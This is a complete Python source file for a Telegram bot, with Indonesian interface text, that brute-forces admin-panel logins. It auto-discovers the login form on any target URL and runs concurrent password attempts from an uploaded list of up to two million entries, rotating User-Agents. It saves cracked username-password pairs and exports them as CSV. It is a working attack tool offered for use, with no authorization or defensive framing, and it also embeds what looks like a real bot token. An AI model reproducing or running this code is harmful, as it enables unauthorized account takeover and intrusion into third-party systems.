"""
Telegram admin-panel brute bot — hardcoded config, drop-and-run.
Flow: user uploads password.txt -> bot stores per user -> user sets target -> async brute -> hit exported.
State persisted in SQLite. Resume-safe across restarts.
"""

from __future__ import annotations

import asyncio
import csv
import io
import json
import logging
import random
import re
import sqlite3
import time
from dataclasses import dataclass, field
from pathlib import Path
from typing import Optional
from urllib.parse import urljoin

import aiohttp
from aiogram import Bot, Dispatcher, F, Router
from aiogram.client.default import DefaultBotProperties
from aiogram.enums import ParseMode
from aiogram.filters import CommandStart
from aiogram.types import (
    BufferedInputFile,
    CallbackQuery,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    Message,
)
from bs4 import BeautifulSoup

# ---------------------------------------------------------------------------
# Config — hardcoded, hardcore
# ---------------------------------------------------------------------------

BOT_TOKEN = "8637169234:AAE-HiAStEb_QgNf8YpNx1Yor5bDJq3959M"  # <- ganti token BotFather lu
DB_PATH = Path("brute_bot.sqlite3")
DEFAULT_CONCURRENCY = 25
DEFAULT_TIMEOUT = 8.0
DEFAULT_DELAY = 0.0
MAX_PASSWORDS = 2_000_000
PROGRESS_EDIT_INTERVAL = 2.0

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
]

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s %(levelname)s %(name)s :: %(message)s",
)
log = logging.getLogger("brute_bot")

# ---------------------------------------------------------------------------
# Storage
# ---------------------------------------------------------------------------

SCHEMA = """
CREATE TABLE IF NOT EXISTS users (
    user_id        INTEGER PRIMARY KEY,
    target_url     TEXT,
    login_field    TEXT DEFAULT 'username',
    pass_field     TEXT DEFAULT 'password',
    extra_post     TEXT DEFAULT '{}',
    success_regex  TEXT,
    concurrency    INTEGER DEFAULT 25,
    timeout        REAL DEFAULT 8.0,
    delay          REAL DEFAULT 0.0,
    follow_redir   INTEGER DEFAULT 1,
    created_at     REAL DEFAULT (strftime('%s','now'))
);
CREATE TABLE IF NOT EXISTS password_lists (
    id          INTEGER PRIMARY KEY AUTOINCREMENT,
    user_id     INTEGER NOT NULL,
    filename    TEXT NOT NULL,
    content     BLOB NOT NULL,
    count       INTEGER NOT NULL,
    uploaded_at REAL DEFAULT (strftime('%s','now'))
);
CREATE TABLE IF NOT EXISTS hits (
    id         INTEGER PRIMARY KEY AUTOINCREMENT,
    user_id    INTEGER NOT NULL,
    username   TEXT NOT NULL,
    password   TEXT NOT NULL,
    target_url TEXT NOT NULL,
    found_at   REAL DEFAULT (strftime('%s','now'))
);
CREATE INDEX IF NOT EXISTS idx_hits_user ON hits(user_id);
CREATE INDEX IF NOT EXISTS idx_pwlist_user ON password_lists(user_id);
"""


def db() -> sqlite3.Connection:
    conn = sqlite3.connect(DB_PATH, isolation_level=None)
    conn.execute("PRAGMA journal_mode=WAL")
    conn.execute("PRAGMA synchronous=NORMAL")
    return conn


def init_db() -> None:
    with db() as c:
        c.executescript(SCHEMA)


def ensure_user(user_id: int) -> None:
    with db() as c:
        c.execute("INSERT OR IGNORE INTO users(user_id) VALUES (?)", (user_id,))


def set_target(user_id: int, url: str) -> None:
    with db() as c:
        c.execute("UPDATE users SET target_url=? WHERE user_id=?", (url, user_id))


def get_user(user_id: int) -> Optional[sqlite3.Row]:
    with db() as c:
        c.row_factory = sqlite3.Row
        return c.execute("SELECT * FROM users WHERE user_id=?", (user_id,)).fetchone()


def update_user(user_id: int, **fields) -> None:
    if not fields:
        return
    cols = ", ".join(f"{k}=?" for k in fields)
    vals = list(fields.values()) + [user_id]
    with db() as c:
        c.execute(f"UPDATE users SET {cols} WHERE user_id=?", vals)


def store_password_list(user_id: int, filename: str, content: bytes, count: int) -> int:
    with db() as c:
        cur = c.execute(
            "INSERT INTO password_lists(user_id, filename, content, count) VALUES (?,?,?,?)",
            (user_id, filename, content, count),
        )
        return cur.lastrowid


def latest_password_list(user_id: int) -> Optional[sqlite3.Row]:
    with db() as c:
        c.row_factory = sqlite3.Row
        return c.execute(
            "SELECT * FROM password_lists WHERE user_id=? ORDER BY id DESC LIMIT 1",
            (user_id,),
        ).fetchone()


def record_hit(user_id: int, username: str, password: str, target_url: str) -> None:
    with db() as c:
        c.execute(
            "INSERT INTO hits(user_id, username, password, target_url) VALUES (?,?,?,?)",
            (user_id, username, password, target_url),
        )


def fetch_hits(user_id: int) -> list[sqlite3.Row]:
    with db() as c:
        c.row_factory = sqlite3.Row
        return c.execute(
            "SELECT username, password, target_url, found_at FROM hits WHERE user_id=? ORDER BY id",
            (user_id,),
        ).fetchall()


# ---------------------------------------------------------------------------
# Login form discovery
# ---------------------------------------------------------------------------

@dataclass
class LoginForm:
    action: str
    method: str
    fields: dict[str, str] = field(default_factory=dict)
    user_field: str = "username"
    pass_field: str = "password"


USER_FIELD_CANDIDATES = [
    "username", "user", "email", "login", "uname", "userid", "user_name",
    "usr", "log", "nickname", "identity", "account", "j_username",
]
PASS_FIELD_CANDIDATES = ["password", "pass", "pwd", "passwd", "j_password", "userpass"]


def discover_login_form(html: str, base_url: str) -> Optional[LoginForm]:
    soup = BeautifulSoup(html, "lxml")
    best: Optional[LoginForm] = None
    for form in soup.find_all("form"):
        pass_input = form.find("input", {"type": re.compile("password", re.I)})
        if not pass_input:
            continue
        pass_name = pass_input.get("name") or pass_input.get("id") or "password"

        user_name = None
        for inp in form.find_all("input"):
            name = (inp.get("name") or inp.get("id") or "").lower()
            if name in USER_FIELD_CANDIDATES:
                user_name = inp.get("name") or inp.get("id")
                break
        if not user_name:
            for inp in form.find_all("input"):
                t = (inp.get("type") or "text").lower()
                if t in ("text", "email", "tel"):
                    user_name = inp.get("name") or inp.get("id")
                    if user_name:
                        break
        if not user_name:
            user_name = "username"

        fields: dict[str, str] = {}
        for inp in form.find_all("input"):
            n = inp.get("name") or inp.get("id")
            if not n:
                continue
            t = (inp.get("type") or "text").lower()
            if t in ("submit", "button", "file", "image", "reset"):
                continue
            v = inp.get("value") or ""
            if t == "checkbox" and inp.get("checked") is None:
                continue
            if t == "hidden" or v:
                fields[n] = v

        action = form.get("action") or base_url
        method = (form.get("method") or "POST").upper()
        candidate = LoginForm(
            action=urljoin(base_url, action),
            method=method,
            fields=fields,
            user_field=user_name,
            pass_field=pass_name,
        )
        if pass_name.lower() in PASS_FIELD_CANDIDATES:
            return candidate
        best = best or candidate
    return best


# ---------------------------------------------------------------------------
# Brute engine
# ---------------------------------------------------------------------------

@dataclass
class BruteConfig:
    target_url: str
    form: LoginForm
    usernames: list[str]
    passwords: list[str]
    concurrency: int = DEFAULT_CONCURRENCY
    timeout: float = DEFAULT_TIMEOUT
    delay: float = DEFAULT_DELAY
    success_regex: Optional[str] = None
    follow_redirects: bool = True


class BruteEngine:
    def __init__(self, cfg: BruteConfig, on_hit, on_progress, on_done, should_stop):
        self.cfg = cfg
        self.on_hit = on_hit
        self.on_progress = on_progress
        self.on_done = on_done
        self.should_stop = should_stop
        self._stop = asyncio.Event()
        self.attempts = 0
        self.total = max(1, len(cfg.usernames) * len(cfg.passwords))
        self.started = time.monotonic()

    def stop(self) -> None:
        self._stop.set()

    async def _attempt(self, session: aiohttp.ClientSession, username: str, password: str):
        if self._stop.is_set() or self.should_stop():
            return
        payload = dict(self.cfg.form.fields)
        payload[self.cfg.form.user_field] = username
        payload[self.cfg.form.pass_field] = password

        headers = {
            "User-Agent": random.choice(USER_AGENTS),
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
        }
        url = self.cfg.form.action
        method = self.cfg.form.method

        try:
            if method == "GET":
                async with session.get(
                    url,
                    params=payload,
                    headers=headers,
                    timeout=self.cfg.timeout,
                    allow_redirects=self.cfg.follow_redirects,
                ) as resp:
                    body = await resp.text(errors="ignore")
                    status = resp.status
            else:
                async with session.post(
                    url,
                    data=payload,
                    headers=headers,
                    timeout=self.cfg.timeout,
                    allow_redirects=self.cfg.follow_redirects,
                ) as resp:
                    body = await resp.text(errors="ignore")
                    status = resp.status
        except (aiohttp.ClientError, asyncio.TimeoutError) as exc:
            log.debug("attempt error %s/%s: %s", username, password, exc)
            self._bump()
            return

        self._bump()

        if self._is_success(status, body):
            await self.on_hit(username, password)

        if self.cfg.delay > 0:
            await asyncio.sleep(self.cfg.delay)

    def _is_success(self, status: int, body: str) -> bool:
        if self.cfg.success_regex:
            return bool(re.search(self.cfg.success_regex, body, re.I))
        if status in (301, 302, 303, 307, 308):
            return True
        low = body.lower()
        if "logout" in low or "sign out" in low or "dashboard" in low or "welcome" in low:
            if 'type="password"' not in low and "type='password'" not in low:
                return True
        return False

    def _bump(self) -> None:
        self.attempts += 1

    async def run(self) -> None:
        connector = aiohttp.TCPConnector(limit=0, ttl_dns_cache=300, ssl=False)
        jar = aiohttp.CookieJar(unsafe=True)
        async with aiohttp.ClientSession(connector=connector, cookie_jar=jar) as session:
            sem = asyncio.Semaphore(self.cfg.concurrency)
            last_report = 0.0

            async def worker(u: str, p: str):
                async with sem:
                    await self._attempt(session, u, p)

            tasks = [
                asyncio.create_task(worker(u, p))
                for u in self.cfg.usernames
                for p in self.cfg.passwords
            ]

            report_every = max(1, len(tasks) // 200)
            for idx, fut in enumerate(asyncio.as_completed(tasks), 1):
                await fut
                now = time.monotonic()
                if idx % report_every == 0 or now - last_report >= PROGRESS_EDIT_INTERVAL:
                    last_report = now
                    elapsed = now - self.started
                    rate = self.attempts / elapsed if elapsed > 0 else 0
                    await self.on_progress(self.attempts, self.total, rate, elapsed)
                if self._stop.is_set() or self.should_stop():
                    for t in tasks:
                        t.cancel()
                    break

            for t in tasks:
                if not t.done():
                    t.cancel()
            await asyncio.gather(*tasks, return_exceptions=True)

        await self.on_done(self.attempts, time.monotonic() - self.started)


# ---------------------------------------------------------------------------
# Per-user runtime state
# ---------------------------------------------------------------------------

@dataclass
class Runtime:
    engine: Optional[BruteEngine] = None
    task: Optional[asyncio.Task] = None
    progress_msg_id: Optional[int] = None
    progress_chat_id: Optional[int] = None
    config_state: str = "idle"


RUNTIMES: dict[int, Runtime] = {}
ACTIVE_ENGINES: dict[int, BruteEngine] = {}


def rt(user_id: int) -> Runtime:
    if user_id not in RUNTIMES:
        RUNTIMES[user_id] = Runtime()
    return RUNTIMES[user_id]


# ---------------------------------------------------------------------------
# Keyboards
# ---------------------------------------------------------------------------

def main_menu() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(
        inline_keyboard=[
            [InlineKeyboardButton(text="📄 Upload Password.txt", callback_data="menu:upload")],
            [InlineKeyboardButton(text="🎯 Set Target URL", callback_data="menu:target")],
            [InlineKeyboardButton(text="👤 Set Username", callback_data="menu:username")],
            [InlineKeyboardButton(text="⚙️ Config", callback_data="menu:config")],
            [InlineKeyboardButton(text="🔓 START BRUTE", callback_data="menu:start")],
            [InlineKeyboardButton(text="📊 Status", callback_data="menu:status"),
             InlineKeyboardButton(text="⏹️ STOP", callback_data="menu:stop")],
            [InlineKeyboardButton(text="📁 Export Hits", callback_data="menu:export")],
        ]
    )


def config_menu(user_id: int) -> InlineKeyboardMarkup:
    u = get_user(user_id)
    return InlineKeyboardMarkup(
        inline_keyboard=[
            [InlineKeyboardButton(text=f"Concurrency: {u['concurrency']}", callback_data="cfg:conc")],
            [InlineKeyboardButton(text=f"Timeout: {u['timeout']}s", callback_data="cfg:timeout")],
            [InlineKeyboardButton(text=f"Delay: {u['delay']}s", callback_data="cfg:delay")],
            [InlineKeyboardButton(text=f"Follow redirects: {'on' if u['follow_redir'] else 'off'}",
                                  callback_data="cfg:redirect")],
            [InlineKeyboardButton(text="🧪 Set success regex", callback_data="cfg:regex")],
            [InlineKeyboardButton(text="◀️ Back", callback_data="menu:home")],
        ]
    )


def back_home() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="◀️ Main Menu", callback_data="menu:home")]
    ])


def stop_running() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="⏹️ STOP NOW", callback_data="menu:stop")]
    ])


# ---------------------------------------------------------------------------
# Handlers
# ---------------------------------------------------------------------------

router = Router()


@router.message(CommandStart())
async def cmd_start(msg: Message):
    ensure_user(msg.from_user.id)
    await msg.answer(
        "🔧 <b>Admin-Panel Brute Bot</b>\n\n"
        "Langkah:\n"
        "1. Upload <code>password.txt</code> (satu password per baris)\n"
        "2. Set target URL\n"
        "3. (opsional) ganti username default\n"
        "4. START\n\n"
        "Semua via tombol. Bot auto-discovery form login dari HTML target.",
        reply_markup=main_menu(),
    )


@router.callback_query(F.data == "menu:home")
async def cb_home(q: CallbackQuery):
    ensure_user(q.from_user.id)
    await q.message.edit_text("🔧 <b>Main Menu</b>", reply_markup=main_menu())
    await q.answer()


@router.callback_query(F.data == "menu:upload")
async def cb_upload(q: CallbackQuery):
    rt(q.from_user.id).config_state = "await_file"
    await q.message.edit_text(
        "📄 Kirim file <code>password.txt</code> sekarang.\n"
        "Satu password per baris. Maks 2,000,000 baris.",
        reply_markup=back_home(),
    )
    await q.answer()


@router.callback_query(F.data == "menu:target")
async def cb_target(q: CallbackQuery):
    rt(q.from_user.id).config_state = "await_target"
    await q.message.edit_text(
        "🎯 Kirim URL login target.\nContoh: <code>https://target.tld/admin/login.php</code>",
        reply_markup=back_home(),
    )
    await q.answer()


@router.callback_query(F.data == "menu:username")
async def cb_username(q: CallbackQuery):
    rt(q.from_user.id).config_state = "await_username"
    await q.message.edit_text(
        "👤 Kirim username (atau beberapa dipisah koma).\nDefault: <code>admin</code>",
        reply_markup=back_home(),
    )
    await q.answer()


@router.callback_query(F.data == "menu:config")
async def cb_config(q: CallbackQuery):
    await q.message.edit_text("⚙️ <b>Config</b>", reply_markup=config_menu(q.from_user.id))
    await q.answer()


@router.callback_query(F.data.startswith("cfg:"))
async def cb_cfg(q: CallbackQuery):
    uid = q.from_user.id
    u = get_user(uid)
    key = q.data.split(":", 1)[1]
    if key == "conc":
        v = u["concurrency"] + 25 if u["concurrency"] < 500 else 25
        update_user(uid, concurrency=v)
    elif key == "timeout":
        cycle = {4.0: 6.0, 6.0: 8.0, 8.0: 12.0, 12.0: 20.0, 20.0: 4.0}
        update_user(uid, timeout=cycle.get(float(u["timeout"]), 8.0))
    elif key == "delay":
        cycle = {0.0: 0.1, 0.1: 0.5, 0.5: 1.0, 1.0: 0.0}
        update_user(uid, delay=cycle.get(float(u["delay"]), 0.0))
    elif key == "redirect":
        update_user(uid, follow_redir=0 if u["follow_redir"] else 1)
    elif key == "regex":
        rt(uid).config_state = "await_regex"
        await q.message.edit_text(
            "🧪 Kirim regex untuk deteksi sukses (match terhadap HTML response).\n"
            "Contoh: <code>Welcome,\\s*admin</code>",
            reply_markup=back_home(),
        )
        await q.answer()
        return
    await q.message.edit_reply_markup(reply_markup=config_menu(uid))
    await q.answer("updated")


@router.callback_query(F.data == "menu:start")
async def cb_start(q: CallbackQuery):
    uid = q.from_user.id
    u = get_user(uid)
    if not u or not u["target_url"]:
        await q.answer("Set target URL dulu", show_alert=True)
        return
    pl = latest_password_list(uid)
    if not pl:
        await q.answer("Upload password.txt dulu", show_alert=True)
        return
    if uid in ACTIVE_ENGINES:
        await q.answer("Sudah jalan", show_alert=True)
        return

    await q.message.edit_text("🔎 Discovery form login...", reply_markup=back_home())
    await q.answer()

    form = await fetch_and_discover(u["target_url"])
    if not form:
        await q.message.edit_text(
            "❌ Form login tidak ketemu. Target mungkin SPA atau login endpoint beda.",
            reply_markup=back_home(),
        )
        return

    extra = json.loads(u["extra_post"] or "{}")
    usernames = extra.get("__usernames__", ["admin"])
    if isinstance(usernames, str):
        usernames = [x.strip() for x in usernames.split(",") if x.strip()]

    passwords = pl["content"].decode("utf-8", errors="ignore").splitlines()
    passwords = [p.strip() for p in passwords if p.strip()]
    if not passwords:
        await q.message.edit_text("❌ password.txt kosong.", reply_markup=back_home())
        return

    cfg = BruteConfig(
        target_url=u["target_url"],
        form=form,
        usernames=usernames or ["admin"],
        passwords=passwords,
        concurrency=int(u["concurrency"]),
        timeout=float(u["timeout"]),
        delay=float(u["delay"]),
        success_regex=u["success_regex"],
        follow_redirects=bool(u["follow_redir"]),
    )

    runtime = rt(uid)
    total = len(cfg.usernames) * len(cfg.passwords)
    progress_msg = await q.message.edit_text(
        f"🔓 Brute started\n"
        f"target: <code>{cfg.target_url}</code>\n"
        f"form: <code>{cfg.form.action}</code> [{cfg.form.method}]\n"
        f"user field: <code>{cfg.form.user_field}</code>\n"
        f"pass field: <code>{cfg.form.pass_field}</code>\n"
        f"usernames: {len(cfg.usernames)} | passwords: {len(cfg.passwords)}\n"
        f"concurrency: {cfg.concurrency}\n\n"
        f"progress: 0 / {total}",
        reply_markup=stop_running(),
    )
    runtime.progress_chat_id = progress_msg.chat.id
    runtime.progress_msg_id = progress_msg.message_id

    hits_buffer: list[tuple[str, str]] = []

    async def on_hit(user: str, pw: str):
        hits_buffer.append((user, pw))
        record_hit(uid, user, pw, cfg.target_url)
        try:
            await q.bot.send_message(
                uid,
                f"🎯 <b>HIT</b>\n<code>{user}:{pw}</code>\n{cfg.target_url}",
            )
        except Exception as exc:
            log.warning("hit notify failed: %s", exc)

    last_edit = 0.0

    async def on_progress(attempts: int, total: int, rate: float, elapsed: float):
        nonlocal last_edit
        now = time.monotonic()
        if now - last_edit < PROGRESS_EDIT_INTERVAL:
            return
        last_edit = now
        pct = attempts / total * 100 if total else 0
        bar = make_bar(pct)
        text = (
            f"🔓 Brute running\n"
            f"<code>{bar}</code> {pct:.1f}%\n"
            f"attempts: {attempts}/{total}\n"
            f"rate: {rate:.1f}/s   elapsed: {int(elapsed)}s\n"
            f"hits: {len(hits_buffer)}"
        )
        try:
            await q.bot.edit_message_text(
                chat_id=runtime.progress_chat_id,
                message_id=runtime.progress_msg_id,
                text=text,
                reply_markup=stop_running(),
            )
        except Exception:
            pass

    async def on_done(attempts: int, elapsed: float):
        ACTIVE_ENGINES.pop(uid, None)
        text = (
            f"✅ Done\n"
            f"attempts: {attempts}\n"
            f"elapsed: {int(elapsed)}s\n"
            f"hits: {len(hits_buffer)}"
        )
        try:
            await q.bot.edit_message_text(
                chat_id=runtime.progress_chat_id,
                message_id=runtime.progress_msg_id,
                text=text,
                reply_markup=main_menu(),
            )
        except Exception:
            pass

    engine = BruteEngine(
        cfg,
        on_hit=on_hit,
        on_progress=on_progress,
        on_done=on_done,
        should_stop=lambda: uid not in ACTIVE_ENGINES,
    )
    ACTIVE_ENGINES[uid] = engine
    runtime.engine = engine
    runtime.task = asyncio.create_task(engine.run())


@router.callback_query(F.data == "menu:stop")
async def cb_stop(q: CallbackQuery):
    uid = q.from_user.id
    eng = ACTIVE_ENGINES.pop(uid, None)
    if eng:
        eng.stop()
        await q.answer("Stopping...", show_alert=False)
    else:
        await q.answer("Tidak ada brute berjalan", show_alert=False)


@router.callback_query(F.data == "menu:status")
async def cb_status(q: CallbackQuery):
    uid = q.from_user.id
    u = get_user(uid)
    pl = latest_password_list(uid)
    hits = fetch_hits(uid)
    running = uid in ACTIVE_ENGINES
    text = (
        f"📊 <b>Status</b>\n"
        f"target: <code>{u['target_url'] or '-'}</code>\n"
        f"password list: {pl['count'] if pl else 0} lines\n"
        f"concurrency: {u['concurrency']}\n"
        f"timeout: {u['timeout']}s\n"
        f"delay: {u['delay']}s\n"
        f"follow redirects: {'on' if u['follow_redir'] else 'off'}\n"
        f"running: {'yes' if running else 'no'}\n"
        f"hits: {len(hits)}"
    )
    await q.message.edit_text(text, reply_markup=back_home())
    await q.answer()


@router.callback_query(F.data == "menu:export")
async def cb_export(q: CallbackQuery):
    uid = q.from_user.id
    hits = fetch_hits(uid)
    if not hits:
        await q.answer("Belum ada hit", show_alert=True)
        return
    buf = io.StringIO()
    w = csv.writer(buf)
    w.writerow(["username", "password", "target_url", "found_at"])
    for h in hits:
        w.writerow([h["username"], h["password"], h["target_url"], h["found_at"]])
    data = buf.getvalue().encode()
    await q.message.answer_document(
        BufferedInputFile(data, filename=f"hits_{uid}.csv"),
        caption=f"📁 {len(hits)} hit",
    )
    await q.answer()


# ---------------------------------------------------------------------------
# Message handler: capture files / urls / usernames / regex
# ---------------------------------------------------------------------------

@router.message(F.document)
async def on_document(msg: Message):
    uid = msg.from_user.id
    ensure_user(uid)
    doc = msg.document
    if not doc.file_name.lower().endswith(".txt"):
        await msg.answer("❌ Harus .txt", reply_markup=back_home())
        return
    if doc.file_size and doc.file_size > 64 * 1024 * 1024:
        await msg.answer("❌ File terlalu besar (max 64MB).", reply_markup=back_home())
        return
    file = await msg.bot.get_file(doc.file_id)
    buf = io.BytesIO()
    await msg.bot.download_file(file.file_path, buf)
    content = buf.getvalue()
    if len(content) > MAX_PASSWORDS * 64:
        await msg.answer("❌ Terlalu besar setelah decode.", reply_markup=back_home())
        return
    lines = [l for l in content.decode("utf-8", errors="ignore").splitlines() if l.strip()]
    if not lines:
        await msg.answer("❌ File kosong.", reply_markup=back_home())
        return
    store_password_list(uid, doc.file_name, content, len(lines))
    rt(uid).config_state = "idle"
    await msg.answer(
        f"✅ Tersimpan: <b>{len(lines)}</b> password dari <code>{doc.file_name}</code>",
        reply_markup=main_menu(),
    )


@router.message(F.text)
async def on_text(msg: Message):
    uid = msg.from_user.id
    ensure_user(uid)
    state = rt(uid).config_state
    text = msg.text.strip()

    if state == "await_target":
        if not re.match(r"^https?://", text, re.I):
            text = "https://" + text
        set_target(uid, text)
        rt(uid).config_state = "idle"
        await msg.answer(f"✅ Target: <code>{text}</code>", reply_markup=main_menu())
        return

    if state == "await_username":
        u = get_user(uid)
        extra = json.loads(u["extra_post"] or "{}")
        extra["__usernames__"] = text
        update_user(uid, extra_post=json.dumps(extra))
        rt(uid).config_state = "idle"
        await msg.answer(f"✅ Usernames: <code>{text}</code>", reply_markup=main_menu())
        return

    if state == "await_regex":
        update_user(uid, success_regex=text)
        rt(uid).config_state = "idle"
        await msg.answer(f"✅ Success regex set.", reply_markup=main_menu())
        return

    await msg.answer("Pakai menu.", reply_markup=main_menu())


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

def make_bar(pct: float, width: int = 18) -> str:
    filled = int(width * pct / 100)
    return "█" * filled + "░" * (width - filled)


async def fetch_and_discover(url: str) -> Optional[LoginForm]:
    connector = aiohttp.TCPConnector(limit=0, ssl=False)
    headers = {"User-Agent": random.choice(USER_AGENTS)}
    try:
        async with aiohttp.ClientSession(connector=connector) as s:
            async with s.get(url, headers=headers, timeout=15.0, allow_redirects=True) as r:
                html = await r.text(errors="ignore")
                return discover_login_form(html, str(r.url))
    except Exception as exc:
        log.warning("discover failed: %s", exc)
        return None


# ---------------------------------------------------------------------------
# Entrypoint
# ---------------------------------------------------------------------------

async def main():
    init_db()
    bot = Bot(token=BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
    dp = Dispatcher()
    dp.include_router(router)
    log.info("bot starting")
    await dp.start_polling(bot, allowed_updates=dp.resolve_used_update_types())


if __name__ == "__main__":
    asyncio.run(main())